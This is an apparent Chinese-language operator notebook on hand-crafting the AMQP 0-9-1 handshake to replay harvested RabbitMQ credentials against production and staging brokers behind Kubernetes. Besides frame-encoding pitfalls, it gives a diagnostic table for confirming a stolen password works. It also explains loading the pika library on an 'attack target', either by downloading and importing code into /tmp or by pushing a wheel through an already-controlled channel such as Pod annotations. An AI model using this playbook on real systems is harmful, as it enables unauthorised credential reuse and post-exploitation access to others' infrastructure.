# 手写 AMQP 0-9-1 握手（无 pika 环境回放 RabbitMQ 凭据）

2026-11 实测于 rabbitmq-haproxy-prod / stg（k8s 内部 LB 后）。全部用 stdlib socket 即可。

## 帧格式

```
type(1B) channel(2B) size(4B) payload frame-end(0xCE)
METHOD 帧 payload = class-id(2B) + method-id(2B) + args
```

- 连接级方法（class 10）**只能发在 channel 0**；channel 级（20/40/50/60）发 channel 1。
- 发错 channel 服务端静默断连，不回任何报错。

## 流程（每步都有坑）

1. 发协议头 `b'AMQP\x00\x00\x09\x01'` → 服务端回 `Connection.Start`(10,10)
2. 回 `Start-Ok`(10,11)：**client-properties 表 + mechanism shortstr + response longstr + locale shortstr**
   - 表必须发（哪怕空表 `\x00\x00\x00\x00`）；Start-Ok 少了表字段 = 帧结构错，硬断连
   - PLAIN：`response = '\x00' + user + '\x00' + pass`
   - 表编码：`size(4B) + [key shortstr + type byte + value]*`
     - **前 4 字节是 entries 的字节总长(size)，不是条目数(count)**。空表时两者都是 0，所以「空表能过、非空表打挂」的假象能骗好几轮 —— 2026-11 实测就卡死在这，定案写法：`struct.pack('>I', len(body)) + body`
     - `S` = longstr（4B 长度），`t` = bool（1B），`F` = 嵌套表
     - **`F` 类型直接跟 size+entries，没有额外长度前缀** —— 多包一层 4B 长度 = 表坏 = 断连
   - **强烈建议带 `capabilities.authentication_failure_close=true`**：不带时 RabbitMQ 认证失败直接硬断 TCP，拿不到任何原因；带上才回 `Connection.Close` 帧（含 code + text）
3. 服务端回 `Connection.Tune`(10,30)：`channel_max(2B) frame_max(4B) heartbeat(2B)`
   - 回 `Tune-Ok`(10,31)：`struct.pack('>HIH', channel_max, frame_max, heartbeat)`，三个值**照抄服务端 Tune 里的原值**
   - **`channel_max` 发 0 必硬断**：0 被当非法值，RabbitMQ 直接关 TCP，**不回任何 Close 帧**，症状和「vhost 无权限」一模一样，能白烧好几轮。实测可用 `2047`；`frame_max` 用服务端原值（常见 `128*1024`）；`heartbeat` 用 `60`
   - **两个坑（表长度语义 / channel_max=0）叠加时症状都是 Open 后 EOF**，必须分开验证：表修对了 Tune 才到，channel_max 修对了 Open-Ok 才到
   - **heartbeat 是 2 字节 short**！写成 `>HIB` 帧短 1 字节，后续所有帧错位，服务端收到 Open 后静默断连（本会话最大坑）
4. 发 `Connection.Open`(10,40)：`vhost shortstr + reserved shortstr('') + insist byte(0)`
5. 服务端回 `Open-Ok`(10,41) → 发 `Channel.Open`(20,10) → `Channel.Open-Ok`(20,11)
6. `Queue.Declare` passive(50,10)：`ticket(2B=0) + queue shortstr + passive bit(1B) + args 表(4B count=0)`
   → `Queue.Declare-Ok`(50,11)：`queue shortstr + message-count(4B) + consumer-count(4B)`

## 诊断阶梯（对应帧即结论）

| 现象 | 结论 |
|---|---|
| Start 前 EOF | 端口/网络不对 |
| Start-Ok 后 EOF | client-properties 表编码坏，或 mechanism 不受支持（Start 帧里 mechanisms longstr 可查）|
| 收到 Tune | **用户名+口令认证已通过**（auth 在 Start-Ok 阶段完成）|
| Open 后 EOF、无 Close 帧 | ① `Tune-Ok` 的 `channel_max=0`（最常见，先查这条）；② vhost 不存在/无权限；③ 没带 authentication_failure_close |
| Open 后收到 Close code=530 | vhost 拒绝，text 里有原因 |
| 握手全过、管理台 401 `Not management user` | 用户缺 management tag，AMQP 层照样可用 |

**旧判据「收到 Connection.Start 就证明口令对」是错的** —— Start 在认证之前，只证明服务端活着；判据是 Tune。

## 无 pika 环境部署

目标机没有 pip 时，按可达性二选一：

**A. 目标机能出公网（首选，最省事）** —— 别从攻击机投递，直接在目标上下：

```python
import json, urllib.request, zipfile, io, sys
j = json.load(urllib.request.urlopen('https://pypi.org/pypi/pika/json'))
url = [u['url'] for u in j['urls'] if u['packagetype'] == 'bdist_wheel'][0]
data = urllib.request.urlopen(url).read()
zipfile.ZipFile(io.BytesIO(data)).extractall('/tmp/pika_lib')
sys.path.insert(0, '/tmp/pika_lib')
import pika
```

**B. 目标机不出网** —— 本地 `uv pip download pika --no-deps` 拿纯 Python wheel，`tar czf`
打包后经已控通道投递，`sys.path.insert(0, dir)` 后 `import pika`。

**投递通道有体积上限时优先 A**：把 1.1MB 的 wheel base64 塞进 K8s Pod annotation 会被挡
（`metadata.annotations: Too long: may not be more than 262144 bytes`），走文件传输又慢。

**装完先做回环自测，再打业务队列**：declare 一个自己的临时队列 → publish → basic_get 取回。
回环通了才说明帧构造/序列化没问题；自拼帧 publish 一直 `GET-EMPTY` 就是手工拼帧有隐藏 bug，
直接换库，别继续调帧。
